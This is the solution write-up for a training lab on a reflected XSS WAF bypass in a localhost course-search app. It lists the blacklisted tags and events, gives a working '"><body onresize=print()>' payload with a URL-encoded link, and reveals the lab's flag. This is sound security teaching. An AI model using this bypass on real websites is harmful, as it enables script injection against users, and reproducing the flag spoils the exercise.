# AWAREX -- Reflected XSS WAF Bypass Lab

## Credentials

| Username | Password | Role |
| --- | --- | --- |
| `player` | `Player@1234` | Student (attacker) |
| `omar` | `Omar@1234` | Student (victim) |

## Solve Steps

1. Open `http://localhost:5213`, sign in as `player` (guest access also
   works), and go to **Course Search**.
2. Search for `CS201`. The results page shows `Search results for: CS201`
   — the value is inserted into the HTML unencoded.
3. Confirm the WAF: `q=<script>alert(1)</script>` →
   `400 Request blocked by WAF`.
4. Fuzz the blacklist. Blocked tags: `script`, `img`, `svg`, `iframe`,
   `a`, `input`, `video`, `object`. Blocked events: `onerror`, `onload`,
   `onclick`, `onmouseover`, `onfocus`. Not blocked: `body`, `onresize`.
5. Break out of the `<p>` wrapper with `">` and inject a second `<body>`
   tag carrying the unblocked event:

   ```text
   "><body onresize=print()>
   ```

   Or open it directly:

   ```text
   http://localhost:5213/courses/search?q=%22%3E%3Cbody%20onresize%3Dprint()%3E
   ```

   The parser merges the second body tag's attributes onto the real
   `<body>`, so the page now carries `onresize="print()"`.
6. Resize the browser window. The print dialog opens — proof that the
   injected handler executed.
7. The results page shows the **Exploit confirmed** panel with the flag:

   ```text
   AWAREX{REFLECTED_XSS_WAF_BYPASS}
   ```

8. Click **Submit Flag** in the header, paste the flag, and confirm.
